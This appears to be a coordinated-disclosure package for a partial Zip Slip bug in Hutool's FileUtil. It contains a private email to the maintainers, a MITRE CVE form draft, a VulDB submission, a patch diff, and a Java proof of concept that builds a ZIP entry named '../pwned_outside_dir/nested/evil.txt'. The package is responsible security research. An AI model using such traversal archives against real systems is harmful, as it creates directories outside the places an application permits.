# Hutool 漏洞官方提报与 CVE 申请全套提报稿

> **已核实通道状态（2026-12-28）**：
> - `https://github.com/chinabugotech/hutool/security` **未开启** GitHub Private Vulnerability Reporting（无 `Report a vulnerability` 入口），页面仅展示 `SECURITY.md` 指定的安全邮箱 **`bugo@bugotech.cn`**。
> - 从仓库 `pom.xml` `<developers>` 与最新提交记录核实维护者联系邮箱：**`bugo@bugotech.cn`**（主维护者 `bugo`）及 **`loolly@gmail.com`**（原作者 `Looly`）。
> - 历史 CVE 分配规律核实：Hutool 维护者自身并非 CNA，近期 Hutool CVE 主要由 **MITRE CNA**（如 `CVE-2025-56769`、`CVE-2023-51075`、`CVE-2023-33695`）和 **VulDB CNA**（如 `CVE-2023-3276`）分配。
>
> **推荐提报流程（两步走）**：
> 1. **第一步（私下联系官方）**：使用下方 **模板 A** 发邮件至 **`bugo@bugotech.cn`**（可抄送 `loolly@gmail.com`），报告漏洞并附补丁，同时询问团队是否开启 GHSA 申请 CVE 或同意由我们向 MITRE / VulDB CNA 申请；
> 2. **第二步（申请 CVE 编号）**：获得官方确认或修复提交链接后（或沟通协调窗口内），直接使用 **模板 B（MITRE CVE 表单逐字段填写稿）** 或 **模板 C（VulDB CNA 提报稿）** 申请 CVE。
>
> *发送前请将所有 `[Your Name / Affiliation]`、`[Your Contact Email]` 替换为你的真实信息。*

---

## 模板 A：发往官方安全邮箱的私下披露邮件（中文，首选）

- **收件人（To）**：`bugo@bugotech.cn`
- **抄送（CC）**：`loolly@gmail.com`
- **邮件主题（Subject）**：`[Security Vulnerability] Hutool FileUtil.file() 在非 Windows 系统下先于 checkSlip() 调用 mkdirs() 导致任意目录创建（部分 Zip Slip，CWE-22）`

---

Hutool 维护团队您好：

我们在对 Hutool 最新版本（`5.8.48`，`v5-master` 提交 `87ec11862baae72914df703e25939eb44a8a843c`）进行安全代码审计时，在 `cn.hutool.core.io.FileUtil` 中发现了一个尚未修复的部分 Zip Slip 漏洞（**CWE-22：路径穿越导致任意目录创建**）。由于 GitHub 仓库未开启 Private Vulnerability Reporting，现按 `SECURITY.md` 指引通过本邮箱私下向团队报告，以便评估与修复。

### 1. 漏洞摘要

- **受影响组件**：`cn.hutool:hutool-core`、`cn.hutool:hutool-extra`
- **受影响版本**：`5.0.5` 至 `5.8.48`（实测 `v5-master` 最新提交 `87ec11862baae72914df703e25939eb44a8a843c` 存在该问题；`buildFile()` 自 `@since 5.0.5` 引入）
- **受影响平台**：非 Windows 平台（Linux / macOS）
- **漏洞类型**：CWE-22（Improper Limitation of a Pathname to a Restricted Directory — Arbitrary Directory Creation）
- **参考严重程度**：Medium（`CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:N`，5.3）
- **安全影响**：当应用程序使用 `ZipUtil.unzip()`、`ZipReader.readTo()`、`SevenZExtractor.extract()`、`StreamExtractor.extract()` 或直接调用 `FileUtil.file(File parent, String path)` 处理用户可控的归档文件或路径时，攻击者可通过包含 `../` 的条目名在**目标目录之外的任意可写位置创建多级目录**（虽然随后的 `checkSlip()` 会抛出 `IllegalArgumentException` 阻止文件内容写入，但磁盘目录创建操作已经执行完毕）。

### 2. 漏洞根因

在 `hutool-core/src/main/java/cn/hutool/core/io/FileUtil.java` 第 `316–321` 行：

```java
public static File file(File parent, String path) {
    if (StrUtil.isBlank(path)) {
        throw new NullPointerException("File path is blank!");
    }
    return checkSlip(parent, buildFile(parent, path));
}
```

由于 Java 参数求值顺序，程序会**先执行 `buildFile(parent, path)`，再将其返回值交给 `checkSlip(parent, ...)` 校验**。而在 `FileUtil.java` 第 `3708–3728` 行的 `buildFile()` 实现中：

```java
private static File buildFile(File outFile, String fileName) {
    // 替换Windows路径分隔符为Linux路径分隔符，便于统一处理
    fileName = fileName.replace('\\', '/');
    if (false == isWindows()
        // 检查文件名中是否包含"/"，不考虑以"/"结尾的情况
        && fileName.lastIndexOf(CharUtil.SLASH, fileName.length() - 2) > 0) {
        final List<String> pathParts = StrUtil.split(fileName, '/', false, true);
        final int lastPartIndex = pathParts.size() - 1;
        for (int i = 0; i < lastPartIndex; i++) {
            // 由于路径拆分，slip不检查，在最后一步检查
            outFile = new File(outFile, pathParts.get(i));
        }
        //noinspection ResultOfMethodCallIgnored
        outFile.mkdirs(); // <--- 缺陷点（L3723）：在 checkSlip() 校验之前执行了目录创建
        fileName = pathParts.get(lastPartIndex);
    }
    return new File(outFile, fileName);
}
```

当 `fileName` 为 `../pwned_outside_dir/nested/evil.txt`（或使用反斜杠 `..\pwned_outside_dir\nested\evil.txt`，因第 `3710` 行会替换为 `/`）时：
1. 在 Linux / macOS 下进入 `if` 分支；
2. 循环拼接出越界父目录 `outFile = <targetDir>/../pwned_outside_dir/nested`；
3. 第 `3723` 行立即调用 `outFile.mkdirs()`，**在目标目录之外创建了多级目录**；
4. 返回后外层 `checkSlip()` 才抛出 `IllegalArgumentException`，但越界目录已被持久化到磁盘。

**受影响的公开 API**：
- `cn.hutool.core.util.ZipUtil.unzip(...)`（底层调用 `ZipReader.readTo()`）
- `cn.hutool.core.compress.ZipReader.readTo(...)`（`ZipReader.java:172`）
- `cn.hutool.extra.compress.extractor.SevenZExtractor.extract(...)`（`SevenZExtractor.java:172`）
- `cn.hutool.extra.compress.extractor.StreamExtractor.extract(...)`（`StreamExtractor.java:143`）
- `cn.hutool.core.io.FileUtil.file(File, String)` / `file(String, String)` / `file(File, String...)`

### 3. 最小复现 PoC（Linux / macOS，JDK 17，Hutool 5.8.48）

```java
import cn.hutool.core.util.ZipUtil;
import java.io.File;
import java.io.FileOutputStream;
import java.nio.file.Files;
import java.util.zip.ZipEntry;
import java.util.zip.ZipOutputStream;

public class HutoolZipSlipMkdirsPoC {
    public static void main(String[] args) throws Exception {
        File workDir = Files.createTempDirectory("hutool-poc-").toFile();
        File targetDir = new File(workDir, "extract_dir");
        targetDir.mkdirs();
        File escapedDir = new File(workDir, "pwned_outside_dir/nested");

        File malZip = new File(workDir, "malicious.zip");
        try (ZipOutputStream zos = new ZipOutputStream(new FileOutputStream(malZip))) {
            zos.putNextEntry(new ZipEntry("../pwned_outside_dir/nested/evil.txt"));
            zos.write("payload".getBytes());
            zos.closeEntry();
        }

        System.out.println("[Before ZipUtil.unzip] escapedDir.exists()=" + escapedDir.exists());
        try {
            ZipUtil.unzip(malZip, targetDir);
        } catch (IllegalArgumentException e) {
            System.out.println("[ZipUtil.unzip] threw " + e.getClass().getSimpleName() + ": " + e.getMessage());
        }
        System.out.println("[After  ZipUtil.unzip] escapedDir.exists()=" + escapedDir.exists()
                + " (isDirectory=" + escapedDir.isDirectory() + ")");
        System.out.println("[After  ZipUtil.unzip] evil.txt exists=" + new File(escapedDir, "evil.txt").exists());
    }
}
```

**实测输出**：

```text
[Before ZipUtil.unzip] escapedDir.exists()=false
[ZipUtil.unzip] threw IllegalArgumentException: New file is outside of the parent dir: evil.txt
[After  ZipUtil.unzip] escapedDir.exists()=true (isDirectory=true)
[After  ZipUtil.unzip] evil.txt exists=false
```

### 4. 修复建议

在创建任何目录之前先完成 `checkSlip()` 边界校验，并在 `mkdirs()` 前对父目录路径规范化：

```diff
--- a/hutool-core/src/main/java/cn/hutool/core/io/FileUtil.java
+++ b/hutool-core/src/main/java/cn/hutool/core/io/FileUtil.java
@@ -317,7 +317,7 @@ public class FileUtil extends PathUtil {
 		if (StrUtil.isBlank(path)) {
 			throw new NullPointerException("File path is blank!");
 		}
-		return checkSlip(parent, buildFile(parent, path));
+		return buildFile(parent, path);
 	}
 
@@ -3706,23 +3706,25 @@ public class FileUtil extends PathUtil {
 	private static File buildFile(File outFile, String fileName) {
+		final File parent = outFile;
 		fileName = fileName.replace('\\', '/');
+		boolean needMkdirs = false;
 		if (false == isWindows()
 			&& fileName.lastIndexOf(CharUtil.SLASH, fileName.length() - 2) > 0) {
 			final List<String> pathParts = StrUtil.split(fileName, '/', false, true);
 			final int lastPartIndex = pathParts.size() - 1;
 			for (int i = 0; i < lastPartIndex; i++) {
 				outFile = new File(outFile, pathParts.get(i));
 			}
-			//noinspection ResultOfMethodCallIgnored
-			outFile.mkdirs();
+			needMkdirs = true;
 			fileName = pathParts.get(lastPartIndex);
 		}
-		return new File(outFile, fileName);
+		final File target = checkSlip(parent, new File(outFile, fileName));
+		if (needMkdirs) {
+			//noinspection ResultOfMethodCallIgnored
+			target.toPath().toAbsolutePath().normalize().getParent().toFile().mkdirs();
+		}
+		return target;
 	}
 }
```

*(或更简洁地直接删除 `buildFile()` 中的 `outFile.mkdirs()`，使 `FileUtil.file()` 在 Linux 与 Windows 上保持一致的无副作用 `File` 构造行为，由调用方按需创建目录。)*

### 5. CVE 申请与负责任披露配合

烦请团队确认是否收到本报告并告知评估及修复排期。若团队确认该安全问题，**也烦请团队协助在 GitHub 仓库创建 Security Advisory 以通过 GitHub CNA 申请分配 CVE 编号；若团队不便通过 GitHub 申请，也请告知，我们可在修复发布后代为向 MITRE CNA 提交 CVE 申请并附官方修复提交链接**。在官方发布补丁前，我们不会公开披露该漏洞的任何技术细节。

此致  
敬礼

Liqiang Ji 
PhD student, Institute of Software, Chinese Academy of Sciences (ISCAS)
SQUARE Research Group — https://github.com/SQUARE-RG | https://square16.org/zh/
GitHub: https://github.com/Carlson-JLQ

---

## 模板 B：MITRE CNA 表单逐字段填写稿（`https://cveform.mitre.org/`）

> **适用时机**：发邮件给 `bugo@bugotech.cn` 后，若维护者已确认漏洞/发布修复 Commit（或超过协调窗口），直接将下表字段粘贴到 MITRE CVE Request Portal（`https://cveform.mitre.org/`）。MITRE 是 Hutool 近期多个 CVE（如 `CVE-2025-56769`、`CVE-2023-51075`、`CVE-2023-33695`）的实际分配机构。

| 表单字段 | 填写内容 |
| :--- | :--- |
| **Select a request type** | `Report Vulnerability / Request CVE ID` |
| **Your Email Address** | `[Your Contact Email]` |
| **Vulnerability Type (CWE)** | `Directory Traversal (CWE-22)` |
| **Vendor of the Product(s)** | `chinabugotech (Hutool / Dromara)` |
| **Affected Product Code Base** | `Hutool (cn.hutool:hutool-core, cn.hutool:hutool-extra)` |
| **Affected Version(s)** | `5.0.5 through 5.8.48`（若有修复版本则补充 `fixed in <version>`） |
| **Has vendor confirmed or acknowledged the vulnerability?** | `Yes`（收到邮件确认后）或 `No (vendor notified on YYYY-MM-DD via bugo@bugotech.cn)` |
| **Attack Type** | `Remote`（当应用解压用户上传归档或拼接用户路径时） |
| **Impact** | `Integrity (Arbitrary Directory Creation outside target directory on non-Windows OSes)` |
| **Affected Component(s)** | `hutool-core/src/main/java/cn/hutool/core/io/FileUtil.java` (`FileUtil.file(File, String)` / `FileUtil.buildFile(File, String)`), reachable via `ZipUtil.unzip`, `ZipReader.readTo`, `SevenZExtractor.extract`, `StreamExtractor.extract` |
| **Attack Vectors** | Crafted archive (ZIP / 7z / TAR) containing an entry with path traversal segments and directory separators (e.g., `../pwned_outside_dir/nested/evil.txt`) extracted on Linux/macOS, or untrusted path passed to `FileUtil.file(parent, path)`. |
| **Suggested Description of the Vulnerability for Use in the CVE** | `A path traversal (partial Zip Slip) vulnerability in cn.hutool.core.io.FileUtil in Hutool 5.0.5 through 5.8.48 allows attackers to create arbitrary nested directories outside the intended target directory on non-Windows platforms via a crafted archive entry or path containing "../" sequences. FileUtil.file(File, String) invokes buildFile() before checkSlip(), and buildFile() executes outFile.mkdirs() on the unvalidated path before checkSlip() throws an IllegalArgumentException. This is reachable through ZipUtil.unzip(), ZipReader.readTo(), SevenZExtractor.extract(), and StreamExtractor.extract().` |
| **CVSS v3.1 (Optional)** | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:N` (`5.3 Medium`) |
| **Reference(s)** | `https://github.com/chinabugotech/hutool` + `[填入官方修复 Commit / Issue / Gist 公开说明链接]` |
| **Discoverer(s) / Credits** | `[Your Name / Affiliation]` |
| **Additional Information** | 粘贴下方「模板 C」中的 PoC 代码与实测输出，以及与维护者邮件沟通时间线。 |

---

## 模板 C：VulDB CNA 提报稿（`https://vuldb.com/`，备选 CNA）

> **适用时机**：如果希望由第三方 CNA 协助跟进厂商并分配 CVE（VulDB 是 Hutool `CVE-2023-3276` 的分配 CNA），登录 `https://vuldb.com/` 后提交以下英文内容：

```markdown
Title: Hutool 5.0.5 - 5.8.48 FileUtil.buildFile() Arbitrary Directory Creation (Partial Zip Slip / CWE-22)

Vendor: chinabugotech / Dromara
Product: Hutool (cn.hutool:hutool-core, cn.hutool:hutool-extra)
Affected Versions: 5.0.5 through 5.8.48 (verified on v5-master commit 87ec11862baae72914df703e25939eb44a8a843c)
Vulnerability Type: CWE-22 (Improper Limitation of a Pathname to a Restricted Directory / Path Traversal)
CVSS v3.1: 5.3 (Medium) - CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:L/A:N
Affected File & Function: hutool-core/src/main/java/cn/hutool/core/io/FileUtil.java -> FileUtil.file(File, String) / FileUtil.buildFile(File, String) (line 3723)

Description:
In Hutool 5.0.5 through 5.8.48, FileUtil.file(File parent, String path) executes `return checkSlip(parent, buildFile(parent, path));`. Because Java evaluates arguments before invoking checkSlip(), buildFile() executes first. On non-Windows platforms (Linux/macOS), when the path contains a directory separator ('/' or '\', normalized at line 3710), buildFile() splits the path, constructs the directory chain, and calls `outFile.mkdirs()` at line 3723 BEFORE checkSlip() validates path containment. Although checkSlip() subsequently throws an IllegalArgumentException and prevents file writes, arbitrary nested directories outside the intended extraction directory have already been created on disk.

Reachable public entry points include:
- cn.hutool.core.util.ZipUtil.unzip(...)
- cn.hutool.core.compress.ZipReader.readTo(...)
- cn.hutool.extra.compress.extractor.SevenZExtractor.extract(...)
- cn.hutool.extra.compress.extractor.StreamExtractor.extract(...)
- cn.hutool.core.io.FileUtil.file(File, String) / file(String, String)

Proof of Concept (Linux/macOS, JDK 17, hutool-core 5.8.48):
1. Create a ZIP archive containing an entry named `../pwned_outside_dir/nested/evil.txt`.
2. Extract it using `ZipUtil.unzip(malZip, targetDir)`.
3. Result: `ZipUtil.unzip` throws `IllegalArgumentException: New file is outside of the parent dir: evil.txt`, `evil.txt` is NOT created, but `<parent_of_targetDir>/pwned_outside_dir/nested` IS created on disk (`exists() == true, isDirectory() == true`).

Vendor Notification Status:
Reported privately to Hutool maintainers at bugo@bugotech.cn (per SECURITY.md) on [YYYY-MM-DD].

CVE Request:
Please evaluate this vulnerability and assign a CVE ID if eligible.

Credit: [Your Name / Affiliation] ([Your Contact Email])
```
